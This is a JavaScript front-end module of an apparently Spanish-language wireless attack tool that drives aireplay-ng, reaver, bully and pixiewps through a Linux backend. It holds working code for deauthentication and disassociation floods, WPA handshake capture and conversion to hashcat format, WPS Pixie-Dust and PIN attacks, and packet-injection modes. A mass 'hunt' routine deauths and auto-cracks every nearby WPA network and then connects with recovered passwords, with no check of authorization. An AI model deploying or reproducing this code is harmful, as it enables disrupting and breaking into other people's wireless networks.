  window.__invoke = guardedInvoke;
}
installD19InvokeGuard();

_restorePersistedLogs();


(function () {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const validMac = (m) => /^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$/.test(String(m || ''));

  window.linuxEngineStatus = async function () {
    try {
      const r = await window.__invoke('linux_engine_status');
      const line = $('linux-engine-status') || $('hw-cap-line');
      if (line) line.textContent = 'Motor Linux: ' + (r && r.ready ? 'OK' : 'ERROR') + ' — ' + (r && r.message ? r.message : '');
      log('[linux] ' + ((r && r.message) || 'sin respuesta'), r && r.ready ? 'ok' : 'warn');
      return r;
    } catch (e) {
      log('[linux] estado: ' + e, 'error');
      return null;
    }
  };

  window.linuxCaptureTarget = async function () {
    if (window._simpleOrchestrating) { log('Espera a que termine el ataque actual.', 'warn'); return false; }
    const bssid = String((typeof getSelectedBssid === 'function' ? getSelectedBssid() : '') || '').trim();
    const ssid = String((typeof targetSsid === 'function' ? targetSsid() : '') || '').trim();
    const ch = Number((typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0) || 0;
    if (!bssid || !ch) { log('Selecciona una red con canal antes de capturar.', 'warn'); return false; }
    if (window._simpleStop) { log('Ataque cancelado.', 'warn'); return false; }
    log(`[captura] (Linux) ${ssid || bssid} CH${ch} 60s + deauth…`, 'warn');
    showProgress(true);
    updateProgress && updateProgress(10, 'Capturando handshake (Linux)…');
    setAttackRunning(true, 'Captura Linux…');
    try {
      const cap = await window.__invoke('linux_capture_pcap', {
        bssid, channel: ch, seconds: 60, deauthCount: 10, client: null,
      });
      if (!cap || !cap.success || !cap.pcap_path) throw new Error((cap && cap.message) || 'Captura Linux sin pcap');
      log('[captura] pcap: ' + cap.pcap_path, 'ok');
      updateProgress && updateProgress(55, 'Convirtiendo a .22000…');
      const conv = await window.__invoke('pcap_to_22000', {
        pcapPath: cap.pcap_path, outPath: null, ssid: ssid || null, bssid,
      });
      if (!conv || !conv.output_file || Number(conv.hashes || 0) <= 0) {
        throw new Error((conv && conv.message) || 'Sin hashes en la captura');
      }
      const inp = $('convert-native-pcap'); if (inp) inp.value = conv.output_file;
      const uh = $('ultra-hash'); if (uh) uh.value = conv.output_file;
      log(`[captura] ${conv.hashes} hash(es) → ${conv.output_file}`, 'ok');
      flowResult(`Captura Linux OK\n${conv.hashes} hash(es)\n${conv.output_file}`);
      updateProgress && updateProgress(100, 'Captura/convertir OK');
      return true;
    } catch (e) {
      log('[captura] ERROR: ' + e, 'error');
      if (typeof setAttackResultBanner === 'function') setAttackResultBanner('err', 'Error: ' + e);
      return false;
    } finally {
      setAttackRunning(false);
      showProgress(false);
    }
  };

  function mxTarget() {
  const bssid = String((typeof getSelectedBssid === 'function' ? getSelectedBssid() : '') || '').trim();
  const channel = Number((typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0) || 0;
  const ssid = String((typeof targetSsid === 'function' ? targetSsid() : '') || '').trim();
  return { bssid, channel, ssid };
}

// Resultado comun de los botones WPS (reaver): panel WPS, PIN en mx-pin,
// banner/flowResult y conexion si hay PSK real (igual que el flujo Auto).
async function handleWpsToolResult(r, target, tag) {
  if (r && r.output) {
    try { if (typeof renderWpsResult === 'function') renderWpsResult(r.output); } catch (e) { /* panel */ }
    logToolOutput(tag, r.output, r.success ? 'ok' : 'info');
  }
  if (r && r.pin) {
    const el = $('mx-pin');
    if (el && !el.value) el.value = r.pin;
  }
  if (r && r.message) log('[WPS] ' + r.message, r.success ? 'ok' : 'warn');
  if (r && r.psk) {
    try { await window.__invoke('wifi_connect', { ssid: (target && target.ssid) || '', password: r.psk, bssid: (target && target.bssid) || '' }); } catch (e) { /* best-effort */ }
    if (typeof setAttackResultBanner === 'function') setAttackResultBanner('ok', 'PSK recuperada por WPS (Linux): ' + r.psk);
    try { flowResult('PSK recuperada por WPS (Linux): ' + r.psk); } catch (e) { /* panel */ }
    return true;
  }
  return !!(r && r.success);
}

window.mxScanWps = async function () {
  if (typeof window.doWpsScanAny === 'function') return window.doWpsScanAny();
  log('[WPS] doWpsScanAny no disponible.', 'warn');
};

window.mxClients = async function () {
  if (typeof window.detectTargetClients === 'function') return window.detectTargetClients();
  log('[clientes] detectTargetClients no disponible.', 'warn');
};

window.mxDeauth = async function () {
  const t = mxTarget();
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  const count = parseInt(valOrEmpty($('mx-deauth-count')?.value) || '10', 10) || 10;
  return window.linuxAirplay({ mode: 'deauth', bssid: t.bssid, channel: t.channel, count });
};

window.mxDeauthClient = async function () {
  const t = mxTarget();
  const client = valOrEmpty($('mx-client')?.value);
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  if (!client) { log('Indica MAC de cliente (o usa Deauth AP).', 'warn'); return; }
  const count = parseInt(valOrEmpty($('mx-deauth-count')?.value) || '10', 10) || 10;
  return window.linuxAirplay({ mode: 'deauth', bssid: t.bssid, channel: t.channel, client, count });
};

window.mxCapture = async function () {
  const t = mxTarget();
  if (!t.bssid || !t.channel) { log('Selecciona una red con BSSID y canal.', 'warn'); return; }
  const atkId = 'mx_capture';
  if (!claimAttack(atkId)) return false;
  log(`[captura] Captura Linux manual contra ${t.ssid || t.bssid} CH${t.channel}.`, 'warn');
  showProgress(true);
  setAttackRunning(true, 'Captura Linux (manual).');
  try {
    const cap = await window.__invoke('linux_capture_pcap', {
      bssid: t.bssid, channel: t.channel, seconds: 75, deauthCount: 10, client: valOrEmpty($('mx-client')?.value) || null,
    });
    if (cap && cap.output) logToolOutput('captura', cap.output, 'info');
    if (!cap || !cap.success || !cap.pcap_path) {
      log('[captura] ' + (cap?.message || 'sin captura'), 'warn');
      return false;
    }
    log('[captura] pcap: ' + cap.pcap_path, 'ok');
    const conv = await window.__invoke('pcap_to_22000', { pcapPath: cap.pcap_path, outPath: null, ssid: t.ssid || null, bssid: t.bssid });
    if (conv && conv.output_file && Number(conv.hashes||0) > 0) {
      window._ultraHashPath = conv.output_file;
      if (typeof markMaterialOrigin === 'function') markMaterialOrigin(conv.output_file, t.bssid, t.ssid);
      log(`[captura] Hash: ${conv.hashes} -> ${conv.output_file}`, 'ok');
      return true;
    }
    log('[captura] Sin hashes en la captura.', 'warn');
    return false;
  } catch (e) {
    log('[captura] ERROR: ' + e, 'error');
    return false;
  } finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxReaverPixie = async function () {
  const t = mxTarget();
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  const atkId = 'mx_reaver_pixie';
  if (!claimAttack(atkId)) return false;
  log(`[WPS] Reaver Pixie Linux contra ${t.ssid || t.bssid} CH${t.channel || '?'}.`, 'warn');
  showProgress(true); setAttackRunning(true, 'Reaver Pixie (Linux).');
  try {
    const r = await window.__invoke('linux_reaver', { bssid: t.bssid, channel: t.channel || 0, pin: null, pixie: true, seconds: linuxSeconds('reaverSeconds', 300) });
    return await handleWpsToolResult(r, t, 'reaver-pixie');
  } catch (e) { log('[WPS] ' + e, 'error'); return false; }
  finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxReaverPin = async function () {
  const t = mxTarget();
  const pin = valOrEmpty($('mx-pin')?.value);
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  if (!pin) { log('Indica el PIN WPS.', 'warn'); return; }
  const atkId = 'mx_reaver_pin';
  if (!claimAttack(atkId)) return false;
  log(`[WPS] Reaver PIN Linux contra ${t.ssid || t.bssid} CH${t.channel || '?'}.`, 'warn');
  showProgress(true); setAttackRunning(true, 'Reaver PIN (Linux).');
  try {
    const r = await window.__invoke('linux_reaver', { bssid: t.bssid, channel: t.channel || 0, pin, pixie: false, seconds: linuxSeconds('reaverSeconds', 300) });
    return await handleWpsToolResult(r, t, 'reaver-pin');
  } catch (e) { log('[WPS] ' + e, 'error'); return false; }
  finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxBullyPixie = async function () {
  const t = mxTarget();
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  const atkId = 'mx_bully_pixie';
  if (!claimAttack(atkId)) return false;
  log(`[WPS] Bully Pixie Linux contra ${t.ssid || t.bssid} CH${t.channel || '?'}.`, 'warn');
  showProgress(true); setAttackRunning(true, 'Bully Pixie (Linux).');
  try {
    const r = await window.__invoke('linux_bully', { bssid: t.bssid, channel: t.channel || 0, pin: null, pixie: true, seconds: linuxSeconds('bullySeconds', 300) });
    return await handleWpsToolResult(r, t, 'bully-pixie');
  } catch (e) { log('[WPS] ' + e, 'error'); return false; }
  finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxBullyPin = async function () {
  const t = mxTarget();
  const pin = valOrEmpty($('mx-pin')?.value);
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  if (!pin) { log('Indica el PIN WPS.', 'warn'); return; }
  const atkId = 'mx_bully_pin';
  if (!claimAttack(atkId)) return false;
  log(`[WPS] Bully PIN Linux contra ${t.ssid || t.bssid} CH${t.channel || '?'}.`, 'warn');
  showProgress(true); setAttackRunning(true, 'Bully PIN (Linux).');
  try {
    const r = await window.__invoke('linux_bully', { bssid: t.bssid, channel: t.channel || 0, pin, pixie: false, seconds: linuxSeconds('bullySeconds', 300) });
    return await handleWpsToolResult(r, t, 'bully-pin');
  } catch (e) { log('[WPS] ' + e, 'error'); return false; }
  finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxPixiewps = async function () {
  const t = mxTarget();
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return; }
  const atkId = 'mx_pixiewps';
  if (!claimAttack(atkId)) return false;
  log(`[WPS] Pixiewps Linux (offline) contra ${t.ssid || t.bssid} CH${t.channel || '?'}. Necesita PKE/PKR/E-Hash1/E-Hash2/AuthKey capturados.`, 'warn');
  showProgress(true); setAttackRunning(true, 'Pixiewps (Linux).');
  try {
    const r = await window.__invoke('linux_pixiewps', {
      bssid: t.bssid, channel: t.channel || 0,
      pke: null, pkr: null, ehash1: null, ehash2: null, authkey: null, e_nonce: null,
      seconds: linuxSeconds('pixiewpsSeconds', 120)
    });
    return await handleWpsToolResult(r, t, 'pixiewps');
  } catch (e) { log('[WPS] ' + e, 'error'); return false; }
  finally {
    if (currentAttackId === atkId) currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

window.mxInjectionTest = async function () {
  return window.linuxAirplay({ mode: 'injection_test' });
};

window.mxAirplay = async function (mode) {
  const t = mxTarget();
  if (!t.bssid) { log('Selecciona una red objetivo en Escanear.', 'warn'); return false; }
  const client = valOrEmpty($('mx-client')?.value) || undefined;
  const count = parseInt(valOrEmpty($('mx-deauth-count')?.value) || '10', 10) || 10;
  const opts = { mode, bssid: t.bssid, channel: t.channel || undefined };
  if (mode === 'deauth' || mode === 'disassoc') {
    opts.client = client;
    opts.count = count;
  } else if (mode === 'cafe-latte') {
    opts.client = client;
  } else if (mode === 'fakeauth') {
    opts.sourceMac = client;
    opts.count = 1;
  } else if (mode === 'arp_replay' || mode === 'chopchop' || mode === 'fragment') {
    opts.sourceMac = client;
  }
  if ((mode === 'fakeauth' || mode === 'chopchop' || mode === 'cafe-latte') && !client) {
    log(`[airplay] ${mode} requiere la MAC del cliente/origen en el campo Cliente (mx-client).`, 'warn');
    return false;
  }
  if (client && !validMac(client)) {
    log(`[airplay] MAC invalida en mx-client: ${client} (formato aa:bb:cc:dd:ee:ff).`, 'warn');
    return false;
  }
  return window.linuxAirplay(opts);
};

window.linuxAirplay = async function (opts) {
    const mode = String(opts.mode || '');
    const bssid = String(opts.bssid || (typeof getSelectedBssid === 'function' ? getSelectedBssid() : '') || '').trim();
    const ch = Number(opts.channel || (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0) || 0;
    if (!['deauth', 'disassoc', 'fakeauth', 'arp_replay', 'chopchop', 'fragment', 'cafe-latte', 'injection_test'].includes(mode)) {
      log(`[airplay] modo no soportado: ${mode}`, 'error');
      return false;
    }
    if (mode !== 'injection_test' && !bssid) { log('Selecciona un BSSID objetivo.', 'warn'); return false; }
    if (mode !== 'injection_test' && !validMac(bssid)) { log('BSSID inválido.', 'warn'); return false; }
    if (mode !== 'injection_test' && !ch) { log('Selecciona un canal objetivo.', 'warn'); return false; }
    const atkId = `airplay_${mode}`;
    if (!claimAttack(atkId)) return false;
    log(`>>> aireplay-ng ${mode} ${bssid || '(test)'} CH${ch || '?'}…`, 'warn');
    showProgress(true);
    setAttackRunning(true, `aireplay-ng ${mode}…`);
    try {
      const r = await window.__invoke('linux_airplay', {
        mode, bssid: bssid || undefined, client: opts.client || undefined,
        count: opts.count, sourceMac: opts.sourceMac || undefined, channel: ch || undefined,
      });
      if (r && r.output) logToolOutput('airplay', r.output, r && r.success ? 'ok' : 'info');
      if (r && r.message) log('[linux-airplay] ' + r.message, r && r.success ? 'ok' : 'warn');
      return !!(r && r.success);
    } catch (e) {
      log('[linux-airplay] ERROR: ' + e, 'error');
      return false;
    } finally {
      if (currentAttackId === atkId) currentAttackId = null;
      setAttackRunning(false);
      showProgress(false);
    }
  };

  window.doDeauth = async function () {
    const bssid = valOrEmpty($('deauth-bssid')?.value);
    const client = valOrEmpty($('deauth-client')?.value) || undefined;
    const cnt = valOrEmpty($('deauth-count')?.value) || '10';
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    log(`Deauth Linux: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt}`, 'warn');
    return window.linuxAirplay({ mode: 'deauth', bssid, client, count: parseInt(cnt, 10) || 10 });
  };

  window.doDisassoc = async function () {
    const bssid = valOrEmpty($('deauth-bssid')?.value);
    const client = valOrEmpty($('deauth-client')?.value) || undefined;
    const cnt = valOrEmpty($('deauth-count')?.value) || '5';
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    log(`Disassoc Linux: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt}`, 'warn');
    return window.linuxAirplay({ mode: 'disassoc', bssid, client, count: parseInt(cnt, 10) || 5 });
  };

  window.doArpreply = async function () {
    const bssid = valOrEmpty($('arpreply-bssid')?.value);
    const mac = valOrEmpty($('arpreply-mac')?.value) || undefined;
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    log(`ARP Replay Linux: AP=${bssid} mac=${mac || 'interfaz'}`, 'warn');
    return window.linuxAirplay({ mode: 'arp_replay', bssid, sourceMac: mac });
  };

  window.doChopChop = async function () {
    const bssid = valOrEmpty($('chopchop-bssid')?.value);
    const srcMac = valOrEmpty($('chopchop-mac')?.value) || undefined;
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    log(`ChopChop Linux: AP=${bssid} src=${srcMac || 'interfaz'}`, 'warn');
    return window.linuxAirplay({ mode: 'chopchop', bssid, sourceMac: srcMac });
  };

  window.doFragment = async function () {
    const bssid = valOrEmpty($('fragment-bssid')?.value);
    const srcMac = valOrEmpty($('fragment-mac')?.value) || undefined;
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    log(`Fragment Linux: AP=${bssid} src=${srcMac || 'interfaz'}`, 'warn');
    return window.linuxAirplay({ mode: 'fragment', bssid, sourceMac: srcMac });
  };

  window.doCafeLatte = async function () {
    const bssid = valOrEmpty($('latte-bssid')?.value);
    const mac = valOrEmpty($('latte-mac')?.value) || undefined;
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    if (!mac) { log('Cafe-latte requiere el MAC del cliente objetivo.', 'warn'); return; }
    log(`Cafe-latte Linux: AP=${bssid} client=${mac}`, 'warn');
    return window.linuxAirplay({ mode: 'cafe-latte', bssid, client: mac });
  };

  window.doFakeauth = async function () {
    const bssid = valOrEmpty($('fakeauth-bssid')?.value);
    const mac = valOrEmpty($('fakeauth-mac')?.value) || undefined;
    if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
    if (!mac) { log('Fakeauth requiere la MAC origen.', 'warn'); return; }
    log(`Fakeauth Linux: AP=${bssid} mac=${mac}`, 'warn');
    return window.linuxAirplay({ mode: 'fakeauth', bssid, sourceMac: mac, count: 1 });
  };

  window.injectionTest = async function () {
    log('Injection test Linux (aireplay-ng --test)…', 'warn');
    return window.linuxAirplay({ mode: 'injection_test' });
  };

  window.doInteractive = async function () {
    log('Inyección interactiva: no disponible en el motor Linux (requiere consola/TTY).', 'warn');
    return false;
  };

  window.doBeaconFlood = async function () {
    log('Beacon Flood con airbase-ng/mdk3: no implementado en Linux en esta build. No se simula.', 'warn');
    return false;
  };

  window.doRogueAp = async function () {
    log('Evil Twin con airbase-ng: no implementado en Linux en esta build. No se simula.', 'warn');
    return false;
  };

  window.doWpsPbc = async function () {
    log('WPS PBC: reaver Linux no soporta PBC y bully no está instalado. Usa wash/detección o PIN. No se simula.', 'warn');
    return false;
  };

  window.doAirodumpScan = async function () {
    const chRaw = valOrEmpty($('airodump-chan')?.value);
    const ch = chRaw ? parseInt(chRaw, 10) : 0;
    const dur = valOrEmpty($('airodump-dur')?.value) ? parseInt($('airodump-dur')?.value, 10) : 60;
    log(`airodump Linux: ch=${ch || 'todos'} dur=${dur}s`, 'info');
    if (!claimAttack('airodump_scan')) return false;
    showProgress(true);
    updateProgress(10, 'Escaneando clientes (Linux/airodump-ng)…');
    try {
      const r = await window.__invoke('linux_clients_scan', { channel: ch || 0, seconds: dur });
      if (r && r.output) logToolOutput('airodump', r.output, 'info');
      if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
      const clients = (r && r.clients) || [];
      if (clients.length) {
        flowResult(`${clients.length} cliente(s) Linux\n` + clients.map(c => `${c.mac} @ ${c.bssid} (${c.frames} frames)`).join('\n'));
      }
      return !!(r && r.success);
    } catch (e) {
      log('[airodump-linux] ERROR: ' + e, 'error');
      return false;
    } finally {
      showProgress(false);
      setAttackRunning(false);
    }
  };

  window.startAicHunter = function (bssid, ssid, channel) {
    if (!bssid) return false;
    log('[cazador] AIC Windows retirado: arrancando cazador Linux.', 'warn');
    startHunterAuthorized(bssid, ssid, channel);
    return true;
  };

  window.runAicHandshake = async function () {
    log('[cazador] Ruta AIC Windows retirada: usa el motor Linux.', 'warn');
    return { success: false, message: 'Ruta Windows retirada; usa el motor Linux.', hash_count: 0, cracked: null };
  };

  window._ensureAdapterForAttack = async function () {
    try {
      const r = await window.__invoke('linux_engine_status');
      return {
        ready: !!(r && r.ready),
        adapters: [],
        roles: { monitor: null, any: null },
        message: (r && r.message) || '',
      };
    } catch (e) {
      return { ready: false, adapters: [], roles: { monitor: null, any: null }, message: String(e) };
    }
  };

  window.applyHardwareGates = async function () {
    if (window._hwGatesDone) return;
    window._hwGatesDone = true;
    const line = $('hw-cap-line');
    try {
      const r = await window.__invoke('linux_engine_status');
      if (line) {
        line.classList.remove('ok', 'no');
        if (r && r.ready) {
          line.classList.add('ok');
          line.innerHTML = '<b>Motor Linux:</b> ✅ operativo · ifaces: ' + esc(((r.interfaces || []).join(', ') || '—')) +
            '. RF solo Linux (WSL2); Windows solo control/crack.';
        } else {
          line.classList.add('no');
          line.innerHTML = '<b>Motor Linux:</b> ⚠️ ' + esc((r && r.message) || 'no disponible');
        }
      }
      log('Hardware Linux: ' + ((r && r.message) || ''), r && r.ready ? 'ok' : 'warn');
    } catch (e) {
      if (line) {
        line.classList.remove('ok', 'no');
        line.classList.add('no');
        line.innerHTML = '<b>Motor Linux:</b> ⚠️ error: ' + esc(String(e));
      }
      log('Hardware Linux error: ' + e, 'error');
    }
  };

  window.maybeStartAutoHunt = async function (bssid, ssid, channel) {
    if (!window._autoHunt || !bssid) return false;
    if (window._simpleStop) return false;
    if (window._simpleOrchestrating) {
      log('[auto-caza] ataque simple en curso; no se lanza bucle Linux para no solapar TX.', 'info');
      return false;
    }
    if (window._hunterActive) return false;
    startHunterAuthorized(bssid, ssid, channel);
    return true;
  };

  window.captureHandshake = async function () {
    return window.linuxCaptureTarget();
  };

  window._linuxHunterCycle = async function (gen) {
    if (!window._hunterActive || window._hunterRunning || !window._hunterTarget) return;
    if (gen == null) gen = window._hunterGen;
    if (gen !== window._hunterGen) return;
    window._hunterRunning = true;
    const t = window._hunterTarget;
    const cy = ++window._hunterCycle;
    const stale = () => gen !== window._hunterGen || !window._hunterActive;
    try {
      log(`[cazador] ciclo ${cy}: Linux deauth+captura ${t.bssid} CH${t.channel}…`, 'info');
      const r = await window.deauthBurst({
        bssid: t.bssid, ssid: t.ssid, channel: t.channel, _hunter: true,
        sustained: true, watch_secs: 90, clientMac: null,
      });
      if (stale()) return;
      if (r && r.success) {
        window._hunterStats.eapol++;
        log(`[cazador] ⚡ ciclo ${cy}: ${r.hashes} hash(es) → ${r.output_file}`, 'ok');
        hunterStatus('⚡ capturado');
        pauseHunterForAttack();
        await autoCrackHandshake(r.output_file, t.ssid, t.bssid);
        return;
      }
      log(`[cazador] ciclo ${cy}: sin material (${r && r.message ? r.message : 'sin hash'}).`, 'warn');
    } catch (e) {
      log(`[cazador] error ciclo ${cy}: ${e}`, 'error');
    } finally {
      window._hunterRunning = false;
      if (gen === window._hunterGen && window._hunterActive && !window._hunterStopRequested) {
        window._hunterTimer = setTimeout(() => window._linuxHunterCycle(gen), 15000);
      }
    }
  };

  window.huntAllNetworks = async function () {
    if (window._huntAllRunning) { log('[cazador-masivo] ya hay una pasada en curso.', 'warn'); return { ok: false }; }
    if (window._simpleOrchestrating) { log('[cazador-masivo] hay un ataque en curso; se omite.', 'warn'); return { ok: false }; }
    window._huntAllRunning = true;
    window._huntAllStop = false;
    try {
      const r = await window.__invoke('linux_scan_networks');
      const all = ((r && r.networks) || []).filter(n => n && n.bssid && /WPA2|WPA/i.test(n.security || '') && Number(n.channel) > 0);
      log(`[cazador-masivo] ${all.length} redes WPA2 del scan Linux.`, 'info');
      let ok = 0, fail = 0;
      for (const n of all) {
        if (window._huntAllStop || window._simpleStop) { log('[cazador-masivo] detenido por el usuario.', 'warn'); break; }
        try {
          if (!(n.ssid && n.channel)) { fail++; log(`[cazador-masivo] ${n.bssid}: sin SSID/canal utilizable.`, 'warn'); continue; }
          log(`[cazador-masivo] ${n.ssid} CH${n.channel}: deauth+captura Linux…`, 'info');
          const b = await window.deauthBurst({
            bssid: n.bssid, ssid: n.ssid, channel: n.channel, _hunter: false,
            sustained: false, watch_secs: 60, clientMac: null,
          });
          if (b && b.success) {
            ok++;
            log(`[cazador-masivo] ⚡ ${n.ssid}: ${b.hashes} hash(es) → ${b.output_file}`, 'ok');
            await autoCrackHandshake(b.output_file, n.ssid, n.bssid);
          } else {
            fail++;
            log(`[cazador-masivo] ${n.ssid}: sin material (${b && b.message ? b.message : 'sin hash'}).`, 'warn');
          }
        } catch (e) {
          fail++;
          log(`[cazador-masivo] ${n.ssid}: ${e}`, 'error');
        }
      }
      log(`[cazador-masivo] FIN: ${ok} con material, ${fail} sin material.`, 'info');
      return { ok: true, captured: ok, failed: fail, total: all.length };
    } catch (e) {
      log(`[cazador-masivo] ERROR: ${e}`, 'error');
      return { ok: false, error: String(e) };
    } finally {
      window._huntAllRunning = false;
    }
  };

  window.doCapture = window.linuxCaptureTarget;

  window.renderScan = function (nets) {
    renderRows(nets);
    if (typeof window.syncTargetList === 'function') window.syncTargetList();
    if (typeof window.renderTargetBar === 'function') window.renderTargetBar();
  };
})();


